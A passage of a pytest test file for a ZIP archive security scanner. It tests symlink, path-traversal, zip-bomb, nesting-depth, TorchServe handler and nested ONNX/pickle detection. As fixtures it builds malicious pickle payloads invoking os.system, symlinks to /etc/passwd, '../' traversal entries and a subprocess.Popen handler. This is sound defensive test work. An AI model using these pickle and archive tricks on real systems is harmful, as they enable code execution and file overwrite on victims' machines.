    def test_dos_entry_with_unix_symlink_bits_is_scanned_as_regular_file(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "fake-symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo("payload.pkl")
            info.create_system = 0
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, b'cos\nsystem\n(S"echo replacement"\ntR.')

        result = self.scanner.scan(str(archive_path))

        assert any(issue.rule_code == "S201" for issue in result.issues)
        assert not any(check.name == "Symlink Safety Validation" for check in result.checks)

    def test_nested_symlink_target_within_archive_root_is_safe(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "nested-safe-symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("target.txt", "safe")
            info = zipfile.ZipInfo("dir/link")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "../target.txt")

        result = self.scanner.scan(str(archive_path))

        assert any(
            check.name == "Symlink Safety Validation"
            and check.status == CheckStatus.PASSED
            and check.details.get("entry") == "dir/link"
            for check in result.checks
        )
        assert not any(issue.rule_code == "S406" for issue in result.issues)

    def test_nested_symlink_target_outside_archive_root_is_rejected(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "nested-unsafe-symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo("dir/link")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "../../evil.txt")

        result = self.scanner.scan(str(archive_path))

        assert any(issue.rule_code == "S406" and issue.details.get("entry") == "dir/link" for issue in result.issues)

    def test_duplicate_symlink_names_validate_current_entry_target(self, tmp_path: Path) -> None:
        """Duplicate symlink entries should validate each ZipInfo target, not the last name alias."""
        import stat

        archive_path = tmp_path / "duplicate_symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as zf:
            first_info = zipfile.ZipInfo("link.txt")
            first_info.create_system = 3
            first_info.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(first_info, "/etc/passwd")

            second_info = zipfile.ZipInfo("link.txt")
            second_info.create_system = 3
            second_info.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(second_info, "safe-target.txt")

        result = self.scanner.scan(str(archive_path))

        failed_symlink_checks = _failed_checks(result, "Symlink Safety Validation")
        assert len(failed_symlink_checks) == 1
        assert failed_symlink_checks[0].details == {
            "entry": "link.txt",
            "target": "/etc/passwd",
        }
        assert any(
            issue.rule_code == "S406"
            and issue.details.get("entry") == "link.txt"
            and issue.details.get("target") == "/etc/passwd"
            and "critical system path" in issue.message.lower()
            for issue in result.issues
        )

    def test_zip_bytes_scanned_single_count(self):
        """Ensure bytes scanned equals the sum of embedded files once."""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                import pickle

                data1 = pickle.dumps({"a": 1})
                data2 = pickle.dumps({"b": 2})
                z.writestr("one.pkl", data1)
                z.writestr("two.pkl", data2)
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            assert result.success is True
            expected = len(data1) + len(data2)
            assert result.bytes_scanned == expected
        finally:
            os.unlink(tmp_path)

    def test_scan_simple_zip(self):
        """Test scanning a simple ZIP file with text files"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                z.writestr("readme.txt", "This is a readme file")
                z.writestr("data.json", '{"key": "value"}')
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            assert result.success is True
            assert result.bytes_scanned > 0
            # May have some debug/info issues about unknown formats
            error_issues = [i for i in result.issues if i.severity == IssueSeverity.CRITICAL]
            assert len(error_issues) == 0
        finally:
            os.unlink(tmp_path)

    def test_scan_zip_with_pickle(self):
        """Test scanning a ZIP file containing a pickle file"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                # Create a simple pickle file
                import pickle

                pickle_data = pickle.dumps({"safe": "data"})
                z.writestr("model.pkl", pickle_data)
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            assert result.success is True
            assert result.bytes_scanned > 0
            # The pickle scanner was run on the embedded file
            # Check that we scanned the pickle data
            assert result.bytes_scanned >= len(pickle_data)
        finally:
            os.unlink(tmp_path)

    def test_scan_nested_zip(self):
        """Test scanning nested ZIP files"""
        # Create inner zip
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as inner_tmp:
            with zipfile.ZipFile(inner_tmp.name, "w") as inner_z:
                inner_z.writestr("inner.txt", "Inner file content")
            inner_path = inner_tmp.name

        try:
            # Create outer zip containing inner zip
            with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as outer_tmp:
                with zipfile.ZipFile(outer_tmp.name, "w") as outer_z:
                    outer_z.write(inner_path, "nested.zip")
                outer_path = outer_tmp.name

            result = self.scanner.scan(outer_path)
            assert result.success is True
            # Should have scanned the nested content
            assert (
                any("nested.zip" in str(issue.location) for issue in result.issues if hasattr(issue, "location"))
                or result.bytes_scanned > 0
            )
        finally:
            os.unlink(inner_path)
            os.unlink(outer_path)

    def test_scan_alternating_zip_tar_enforces_shared_depth_limit(self, tmp_path: Path) -> None:
        """Archive depth should not reset when recursion alternates between ZIP and TAR."""
        inner_zip = tmp_path / "inner.zip"
        with zipfile.ZipFile(inner_zip, "w") as archive:
            archive.writestr("payload.txt", "deep content")

        middle_tar = tmp_path / "middle.tar"
        with tarfile.open(middle_tar, "w") as archive:
            archive.add(inner_zip, arcname="inner.zip")

        outer_zip = tmp_path / "outer.zip"
        with zipfile.ZipFile(outer_zip, "w") as archive:
            archive.write(middle_tar, arcname="middle.tar")

        scanner = ZipScanner(config={"max_zip_depth": 2, "max_tar_depth": 2})
        result = scanner.scan(str(outer_zip))

        depth_checks = _failed_checks(result, "ZIP Depth Bomb Protection")
        assert len(depth_checks) == 1
        assert "maximum zip nesting depth (2) exceeded" in depth_checks[0].message.lower()
        assert depth_checks[0].location == f"{outer_zip}:middle.tar:inner.zip"
        assert depth_checks[0].severity == IssueSeverity.WARNING
        assert depth_checks[0].rule_code == "S410"
        assert "zip_depth_limit" in result.metadata["scan_outcome_reasons"]

    def test_scan_nested_mar_enforces_shared_depth_limit(self, tmp_path: Path) -> None:
        """Archive depth should not reset when ZIP recursion enters TorchServe MAR files."""
        nested_mar = tmp_path / "model.mar"
        with zipfile.ZipFile(nested_mar, "w") as archive:
            archive.writestr(
                "MAR-INF/MANIFEST.json",
                '{"model": {"handler": "handler.py", "serializedFile": "weights.bin"}}',
            )
            archive.writestr("handler.py", "def handle(data, context):\n    return data\n")
            archive.writestr("weights.bin", "weights")

        outer_zip = tmp_path / "outer.zip"
        with zipfile.ZipFile(outer_zip, "w") as archive:
            archive.write(nested_mar, arcname="model.mar")

        scanner = ZipScanner(config={"max_mar_depth": 1})
        result = scanner.scan(str(outer_zip))

        depth_checks = _failed_checks(result, "TorchServe MAR Depth Limit")
        assert len(depth_checks) == 1
        assert "maximum .mar recursion depth (1) exceeded" in depth_checks[0].message.lower()
        assert depth_checks[0].location == f"{outer_zip}:model.mar"

    def test_scan_manifestless_mar_runs_python_handler_static_analysis(self, tmp_path: Path) -> None:
        """Manifest-less .mar archives should still statically analyze Python handlers."""
        mar_path = tmp_path / "handler_only.mar"
        with zipfile.ZipFile(mar_path, "w") as archive:
            archive.writestr(
                "handler.py",
                "import subprocess\nsubprocess.Popen(['echo', 'pwned'])\n",
            )

        result = self.scanner.scan(str(mar_path))

        assert result.success is False
        assert result.has_errors is True

        handler_failures = _failed_checks(result, "TorchServe Handler Static Analysis")
        assert len(handler_failures) == 1
        assert "high-risk execution primitives" in handler_failures[0].message.lower()
        assert handler_failures[0].details.get("entry") == "handler.py"
        assert handler_failures[0].details.get("risky_calls") == ["subprocess.Popen"]
        assert handler_failures[0].location == f"{mar_path}:handler.py"

    def test_scan_manifestless_mar_skips_oversized_python_handler_analysis(self, tmp_path: Path) -> None:
        """Oversized .mar Python handlers should report skipped bounded analysis."""
        mar_path = tmp_path / "oversized_handler.mar"
        oversized_handler_source = "print('x')\n" * 100
        with zipfile.ZipFile(mar_path, "w") as archive:
            archive.writestr("handler.py", oversized_handler_source)

        scanner = ZipScanner(config={"max_mar_python_analysis_bytes": 16})
        result = scanner.scan(str(mar_path))

        handler_failures = _failed_checks(result, "TorchServe Handler Static Analysis")
        assert len(handler_failures) == 1
        assert handler_failures[0].severity == IssueSeverity.INFO
        assert "oversized entry" in handler_failures[0].message.lower()
        assert "limit is 16 bytes" in handler_failures[0].message.lower()
        assert handler_failures[0].details.get("entry") == "handler.py"
        assert handler_failures[0].details.get("size_limit") == 16
        assert handler_failures[0].location == f"{mar_path}:handler.py"
        assert "torchserve_handler_size_limit" in result.metadata["scan_outcome_reasons"]
        _assert_inconclusive_zip_scan_not_cached(
            mar_path,
            "torchserve_handler_size_limit",
            tmp_path / "oversized-handler-cache",
            max_mar_python_analysis_bytes=16,
        )

    def test_scan_manifestless_mar_reports_malformed_python_handler(self, tmp_path: Path) -> None:
        """Manifest-less .mar handlers with invalid syntax should emit parse-error analysis checks."""
        mar_path = tmp_path / "malformed_handler.mar"
        with zipfile.ZipFile(mar_path, "w") as archive:
            archive.writestr("handler.py", "def handle(data, context)\n    return data\n")

        result = self.scanner.scan(str(mar_path))
        assert result.success is False
        assert result.has_warnings is False
        assert result.has_errors is False

        handler_failures = _failed_checks(result, "TorchServe Handler Static Analysis")
        assert len(handler_failures) == 1
        assert handler_failures[0].severity == IssueSeverity.INFO
        assert "unable to parse python entry for static analysis" in handler_failures[0].message.lower()
        assert handler_failures[0].details.get("entry") == "handler.py"
        assert handler_failures[0].details.get("analysis_kind") == "syntax"
        assert "expected ':'" in str(handler_failures[0].details.get("parse_error")).lower()
        assert handler_failures[0].location == f"{mar_path}:handler.py"
        assert "torchserve_handler_parse_failed" in result.metadata["scan_outcome_reasons"]
        _assert_inconclusive_zip_scan_not_cached(
            mar_path,
            "torchserve_handler_parse_failed",
            tmp_path / "malformed-handler-cache",
        )

    def test_scan_manifestless_mar_unreadable_python_handler_is_inconclusive(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Unavailable fallback handler bytes should not be reported as malicious content."""
        mar_path = tmp_path / "unreadable_handler.mar"
        with zipfile.ZipFile(mar_path, "w") as archive:
            archive.writestr("handler.py", "def handle(data, context):\n    return data\n")

        real_open = open

        def fail_handler_read(path: str, mode: str = "r", *args: Any, **kwargs: Any) -> Any:
            if mode == "rb" and path.endswith("_handler.py"):
                raise OSError("simulated fallback handler read failure")
            return real_open(path, mode, *args, **kwargs)

        monkeypatch.setattr(zip_scanner_module, "open", fail_handler_read, raising=False)

        result = self.scanner.scan(str(mar_path))
        handler_failures = _failed_checks(result, "TorchServe Handler Static Analysis")
        assert len(handler_failures) == 1
        assert handler_failures[0].severity == IssueSeverity.INFO
        assert "torchserve_handler_read_failed" in result.metadata["scan_outcome_reasons"]
        _assert_inconclusive_zip_scan_not_cached(
            mar_path,
            "torchserve_handler_read_failed",
            tmp_path / "unreadable-handler-cache",
        )

    def test_scan_extensionless_nested_zip_recurses(self, tmp_path: Path) -> None:
        """Extensionless ZIP members should be recursively scanned by content."""
        inner_zip = io.BytesIO()
        with zipfile.ZipFile(inner_zip, "w") as inner_archive:
            inner_archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo pwned"\ntR.')

        archive_path = tmp_path / "outer.zip"
        with zipfile.ZipFile(archive_path, "w") as outer_archive:
            outer_archive.writestr("nested", inner_zip.getvalue())

        result = self.scanner.scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is True
        assert any(
            check.details.get("zip_entry") == "nested:payload.pkl"
            and check.location == f"{archive_path}:nested:payload.pkl"
            for check in result.checks
        ), f"Expected nested extensionless ZIP checks, got: {[(c.location, c.details) for c in result.checks]}"
        assert any(
            issue.severity == IssueSeverity.CRITICAL
            and issue.details.get("zip_entry") == "nested:payload.pkl"
            and issue.location == f"{archive_path}:nested:payload.pkl"
            and ("os.system" in issue.message.lower() or "posix.system" in issue.message.lower())
            for issue in result.issues
        ), (
            "Expected critical nested pickle finding, got: "
            f"{[(i.location, i.message, i.details) for i in result.issues]}"
        )

    def test_scan_extensionless_nested_gzip_recurses_by_header(self, tmp_path: Path) -> None:
        """Extensionless gzip members should route through CompressedScanner by header."""
        archive_path = tmp_path / "outer.zip"
        payload = b'cos\nsystem\n(S"echo zipped gzip payload"\ntR.'
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("compressed_payload", gzip.compress(payload))

        result = self.scanner.scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is True
        routing_checks = [check for check in result.checks if check.name == "Compressed Wrapper Inner Scanner Routing"]
        assert any(
            check.details.get("inner_scanner") == "pickle" and check.details.get("zip_entry") == "compressed_payload"
            for check in routing_checks
        ), f"Expected compressed nested routing check, got: {[(c.location, c.details) for c in routing_checks]}"
        assert any(
            issue.severity == IssueSeverity.CRITICAL
            and issue.details.get("zip_entry") == "compressed_payload"
            and ("os.system" in issue.message.lower() or "posix.system" in issue.message.lower())
            for issue in result.issues
        ), (
            "Expected critical nested compressed pickle finding, got: "
            f"{[(i.location, i.message, i.details) for i in result.issues]}"
        )

    def test_scan_extensionless_nested_gzip_benign_text_does_not_route_to_pickle(self, tmp_path: Path) -> None:
        """Extensionless gzip text should not be treated as a nested pickle just because it is compressed."""
        archive_path = tmp_path / "outer-benign.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("compressed_payload", gzip.compress(b"just some harmless text\n"))

        result = self.scanner.scan(str(archive_path))

        routing_checks = [
            check
            for check in result.checks
            if check.name == "Compressed Wrapper Inner Scanner Routing"
            and check.details.get("zip_entry") == "compressed_payload"
        ]
        assert not any(check.details.get("inner_scanner") == "pickle" for check in routing_checks), (
            "Expected benign gzip text to avoid pickle routing, got: "
            f"{[(check.location, check.details) for check in routing_checks]}"
        )
        assert not [
            issue
            for issue in result.issues
            if issue.severity == IssueSeverity.CRITICAL and issue.details.get("zip_entry") == "compressed_payload"
        ]

    def test_nested_keras_member_routes_through_nested_scan_callback(self, tmp_path: Path) -> None:
        """Nested ZIP-based members should preserve ZIP depth and use the injected callback."""
        nested_keras = io.BytesIO()
        with zipfile.ZipFile(nested_keras, "w"):
            pass

        archive_path = tmp_path / "outer.zip"
        with zipfile.ZipFile(archive_path, "w") as outer_archive:
            outer_archive.writestr("nested_model.keras", nested_keras.getvalue())

        dispatched_result = ScanResult(scanner_name="keras_zip")
        dispatched_result.metadata["file_size"] = len(nested_keras.getvalue())
        dispatched_result.finish(success=True)

        callback_calls: list[tuple[str, dict[str, Any] | None]] = []

        def scan_nested_member(path: str, config: dict[str, Any] | None = None) -> ScanResult:
            callback_calls.append((path, config))
            return dispatched_result

        scanner = ZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: scan_nested_member})
        result = scanner.scan(str(archive_path))

        assert result.success is True
        assert len(callback_calls) == 1

        scan_path, scan_config = callback_calls[0]
        assert scan_path.endswith(".keras")
        assert scan_config is not None
        assert scan_config["_zip_depth"] == 1

        assert result.metadata["contents"] == [
            {
                "path": f"{archive_path}:nested_model.keras",
                "type": "keras_zip",
                "size": len(nested_keras.getvalue()),
            }
        ]

    def test_nested_zip_inherits_deferred_entry_policy_with_file_limit(self, tmp_path: Path) -> None:
        class DeferredPolicy(dict[str, Any]):
            def get(self, key: str, default: Any = None) -> Any:
                if key == "max_entry_size":
                    self.update(max_entry_size=65536, max_zip_depth=1)
                return super().get(key, default)

        nested = io.BytesIO()
        with zipfile.ZipFile(nested, "w") as inner:
            inner.writestr("payload.txt", b"benign data")
        path = tmp_path / "outer.zip"
        with zipfile.ZipFile(path, "w") as outer:
            outer.writestr("nested.zip", nested.getvalue())

        scanner = ZipScanner(config=DeferredPolicy(max_file_size=1024 * 1024))
        result = scanner.scan(str(path))
        assert not result.success
        assert result.metadata["analysis_incomplete"] is True
        assert any(issue.rule_code == "S410" for issue in result.issues)

    def test_max_depth_limit_on_extensionless_nested_zip_chain(self, tmp_path: Path) -> None:
        """Extensionless nested ZIP chains should still honor max_zip_depth."""
        nested_zip_bytes = io.BytesIO()
        with zipfile.ZipFile(nested_zip_bytes, "w") as nested_archive:
            nested_archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo pwned"\ntR.')

        for entry_name in ("level2", "level1", "level0"):
            parent_zip_bytes = io.BytesIO()
            with zipfile.ZipFile(parent_zip_bytes, "w") as parent_archive:
                parent_archive.writestr(entry_name, nested_zip_bytes.getvalue())
            nested_zip_bytes = parent_zip_bytes

        archive_path = tmp_path / "outer.zip"
        archive_path.write_bytes(nested_zip_bytes.getvalue())

        result = ZipScanner(config={"max_zip_depth": 2}).scan(str(archive_path))

        assert result.success is False
        assert any(
            issue.message == "Maximum ZIP nesting depth (2) exceeded"
            and issue.severity == IssueSeverity.WARNING
            and issue.rule_code == "S410"
            and issue.location == f"{archive_path}:level0:level1"
            and issue.details.get("zip_entry") == "level0:level1"
            and issue.details.get("depth") == 2
            and issue.details.get("max_depth") == 2
            for issue in result.issues
        ), f"Expected extensionless depth issue, got: {[(i.location, i.message, i.details) for i in result.issues]}"
        assert not any(
            issue.severity == IssueSeverity.CRITICAL
            and ("os.system" in issue.message.lower() or "posix.system" in issue.message.lower())
            for issue in result.issues
        ), f"Depth limit should stop payload scan, got: {[(i.location, i.message) for i in result.issues]}"
        assert "zip_depth_limit" in result.metadata["scan_outcome_reasons"]
        _assert_inconclusive_zip_aggregate_not_cached(
            archive_path,
            "zip_depth_limit",
            tmp_path / "depth-limit-cache",
            expected_exit_code=1,
            expected_security_findings=True,
            max_zip_depth=2,
        )

    def test_directory_traversal_detection(self):
        """Test detection of directory traversal attempts in ZIP files"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                # Create entries with directory traversal attempts
                z.writestr("../../../etc/passwd", "malicious content")
                z.writestr("/etc/passwd", "malicious content")
                z.writestr("safe.txt", "safe content")
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            assert result.success is False

            # Should have detected directory traversal attempts
            traversal_issues = [
                i
                for i in result.issues
                if "path traversal" in i.message.lower() or "directory traversal" in i.message.lower()
            ]
            assert len(traversal_issues) >= 2

            # Check severity
            for issue in traversal_issues:
                assert issue.severity == IssueSeverity.CRITICAL
        finally:
            os.unlink(tmp_path)

    def test_windows_traversal_detection(self):
        """Ensure Windows-style path traversal is caught"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                z.writestr("..\\evil.txt", "malicious")
                z.writestr("safe.txt", "ok")
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            traversal_issues = [i for i in result.issues if "path traversal" in i.message.lower()]
            assert len(traversal_issues) >= 1
            for issue in traversal_issues:
                assert issue.severity == IssueSeverity.CRITICAL
        finally:
            os.unlink(tmp_path)

    def test_zip_bomb_detection(self, tmp_path: Path) -> None:
        """High compression-ratio entries should be reported without extracting them."""
        archive_path = tmp_path / "suspicious.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr("suspicious.txt", "A" * (2 * 1024 * 1024))

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths, finish=False)

        scanner = ZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan})
        result = scanner.scan(str(archive_path))

        assert result.success is False
        assert nested_scan_paths == []

        compression_issues = [i for i in result.issues if "compression ratio" in i.message.lower()]
        assert len(compression_issues) == 1
        assert compression_issues[0].rule_code == "S410"
        assert compression_issues[0].details["entry"] == "suspicious.txt"
        assert "skipping extraction" in compression_issues[0].message

    def test_small_high_compression_ratio_entry_stays_clean(self, tmp_path: Path) -> None:
        """Small repetitive metadata should not be treated as a ZIP bomb."""
        archive_path = tmp_path / "metadata.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr("metadata.txt", "A" * 16384)

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths, finish=False)

        scanner = ZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan})
        result = scanner.scan(str(archive_path))

        assert result.success is True
        assert any(path.endswith("_metadata.txt") for path in nested_scan_paths)
        assert not [issue for issue in result.issues if issue.rule_code == "S410"]
        compression_checks = [
            check
            for check in result.checks
            if check.name == "Compression Ratio Check" and check.details.get("entry") == "metadata.txt"
        ]
        assert len(compression_checks) == 1
        assert compression_checks[0].status == CheckStatus.PASSED
        assert "size floor" in compression_checks[0].message
        assert compression_checks[0].details["min_uncompressed_size"] == 1024 * 1024

    def test_configured_skip_entry_is_incomplete_and_not_recursively_scanned(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "owned-entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("metadata.json", b'{"owned": true}')
            archive.writestr("payload.bin", b"payload")

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths)

        scanner = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "skip_archive_entries": ["metadata.json"],
            }
        )
        result = scanner.scan(str(archive_path))

        assert result.success is False
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.details["entry"] == "metadata.json"
            for check in _failed_checks(result, "ZIP Member Analysis Coverage")
        )
        assert not any(path.endswith("_metadata.json") for path in nested_scan_paths)
        assert any(path.endswith("_payload.bin") for path in nested_scan_paths)

    def test_security_only_entry_preserves_generic_security_scan_without_nested_dispatch(
        self,
        tmp_path: Path,
    ) -> None:
        archive_path = tmp_path / "security-only-executable.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.weights.h5", b"\x7fELF" + (b"\x00" * 64))

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths)

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["model.weights.h5"],
            }
        ).scan(str(archive_path))

        assert nested_scan_paths == []
        assert any(
            check.details["entry"] == "model.weights.h5"
            for check in _failed_checks(result, "Executable Archive Member Detection")
        )
        assert result.metadata["contents"] == [
            {
                "path": f"{archive_path}:model.weights.h5",
                "type": "security_only",
                "size": 68,
            }
        ]

    def test_security_only_benign_entry_stays_clean_without_nested_dispatch(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "security-only-benign.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.weights.h5", b"\x89HDF\r\n\x1a\n" + (b"\x00" * 64))

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths)

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["model.weights.h5"],
            }
        ).scan(str(archive_path))

        assert nested_scan_paths == []
        assert not _failed_checks(result, "Executable Archive Member Detection")
        assert result.metadata["contents"] == [
            {
                "path": f"{archive_path}:model.weights.h5",
                "type": "security_only",
                "size": 72,
            }
        ]

    def test_content_only_entry_dispatches_without_untrusted_suffix(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "content-only.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.weights.h5", b"content-routed payload")

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths)

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                ZIP_CONTENT_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["model.weights.h5"],
            }
        ).scan(str(archive_path))

        assert len(nested_scan_paths) == 1
        assert Path(nested_scan_paths[0]).suffix == ""
        assert result.metadata["contents"] == [
            {
                "path": f"{archive_path}:model.weights.h5",
                "type": "test",
                "size": 22,
            }
        ]

    def test_zip_bomb_detection_skips_only_suspicious_entry(self, tmp_path: Path) -> None:
        """Suspicious entries should be skipped while safe entries still route to nested scanning."""
        archive_path = tmp_path / "mixed.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr("suspicious.txt", "A" * (2 * 1024 * 1024))
            z.writestr("safe.bin", os.urandom(4096))

        nested_scan_paths: list[str] = []

        nested_scan = _nested_scan_recorder(nested_scan_paths, finish=False)

        scanner = ZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan})
        result = scanner.scan(str(archive_path))

        assert result.success is False
        assert not any(path.endswith("_suspicious.txt") for path in nested_scan_paths)
        assert any(path.endswith("_safe.bin") for path in nested_scan_paths)

        compression_issues = [i for i in result.issues if i.rule_code == "S410"]
        assert len(compression_issues) == 1
        assert compression_issues[0].details["entry"] == "suspicious.txt"

    def test_nested_zip_dispatch_does_not_route_generic_bin_zip_to_pickle(self, tmp_path: Path) -> None:
        """A generic ZIP archive named .bin should not be forced through pickle routing."""
        archive_path = tmp_path / "weights.bin"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("metadata.txt", "not a pickle")

        assert _select_nested_scanner_id(str(archive_path)) == "zip"

    def test_nested_member_routes_misnamed_onnx_by_header(self, tmp_path: Path) -> None:
        """A model header should route nested members even when their suffix is generic."""
        pytest.importorskip("onnx")
        archive_path = tmp_path / "outer.zip"
        onnx_path = create_mock_onnx(tmp_path / "model.onnx")
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.payload", onnx_path.read_bytes())

        result = self.scanner.scan(str(archive_path))

        assert any(
            entry["path"] == f"{archive_path}:model.payload" and entry["type"] == "onnx"
            for entry in result.metadata["contents"]
        )

    def test_nested_member_routes_prefixed_misnamed_onnx_by_structure(self, tmp_path: Path) -> None:
        """Unknown leading protobuf content must not hide a nested ONNX member."""
        pytest.importorskip("onnx")
        archive_path = tmp_path / "outer.zip"
        onnx_path = create_mock_onnx(tmp_path / "model.onnx", op_type="PythonOp")
        prefix_mock_onnx_with_unknown_field(onnx_path, value_size=(1024 * 1024) + 32)
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.jpg", onnx_path.read_bytes())

        result = self.scanner.scan(str(archive_path))

        assert any(
            entry["path"] == f"{archive_path}:model.jpg" and entry["type"] == "onnx"
            for entry in result.metadata["contents"]
        )
        assert any(issue.details.get("op_type") == "PythonOp" for issue in result.issues)

    def test_nested_member_routes_group_budget_prefixed_misnamed_onnx(self, tmp_path: Path) -> None:
        """A bounded legal group prefix must not hide malicious nested ONNX."""
        pytest.importorskip("onnx")
        archive_path = tmp_path / "outer.zip"
        onnx_path = create_mock_onnx(tmp_path / "model.onnx", op_type="PythonOp")
        prefix_mock_onnx_with_unknown_group(onnx_path)
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.jpg", onnx_path.read_bytes())

        result = self.scanner.scan(str(archive_path))

        assert any(
            entry["path"] == f"{archive_path}:model.jpg" and entry["type"] == "onnx"
            for entry in result.metadata["contents"]
        )
        assert any(issue.details.get("op_type") == "PythonOp" for issue in result.issues)

    def test_nested_declared_onnx_candidate_keeps_extension_owner_when_dependency_missing(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """A declared nested .onnx keeps normal ONNX ownership even with ambiguous magic."""
        pytest.importorskip("onnx")
        archive_path = tmp_path / "outer.zip"
        onnx_path = create_mock_onnx(tmp_path / "model.onnx")
        prefix_mock_onnx_with_unknown_group(onnx_path)
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.onnx", onnx_path.read_bytes())

        monkeypatch.setattr("modelaudit.scanners.onnx_scanner._check_onnx", lambda: False)

        result = self.scanner.scan(str(archive_path))

        assert any(
            entry["path"] == f"{archive_path}:model.onnx" and entry["type"] == "onnx"
            for entry in result.metadata["contents"]
        )
        assert any(check.name == "ONNX Capability Check" for check in result.checks)
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)
        assert not any(check.name == "ONNX Candidate Analysis" for check in result.checks)

    def test_nested_member_does_not_route_prefixed_generic_protobuf_as_onnx(self, tmp_path: Path) -> None:
        """An unknown protobuf prefix alone must not promote a nested member."""
        archive_path = tmp_path / "outer.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("metadata.jpg", b"\xa2\x06\x04xxxx\x12\x02\x08\x01")

        result = self.scanner.scan(str(archive_path))

        assert any(
            entry["path"] == f"{archive_path}:metadata.jpg" and entry["type"] == "unknown"
            for entry in result.metadata["contents"]
        )
        assert not any(issue.details.get("op_type") == "PythonOp" for issue in result.issues)

    def test_max_depth_limit(self):
        """Test that maximum nesting depth is enforced"""
        # Create deeply nested zips
        current_path = None
        paths_to_delete = []

        try:
            # Create 10 levels of nested zips
            for i in range(10):
                with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
                    with zipfile.ZipFile(tmp.name, "w") as z:
                        if current_path:
                            z.write(current_path, f"level{i}.zip")
                        else:
                            z.writestr("deepest.txt", "Deep content")
                    paths_to_delete.append(tmp.name)
                    current_path = tmp.name

            # Scan the outermost zip
            assert current_path is not None  # Should be set by the loop above
            scanner = ZipScanner(config={"max_zip_depth": 3})
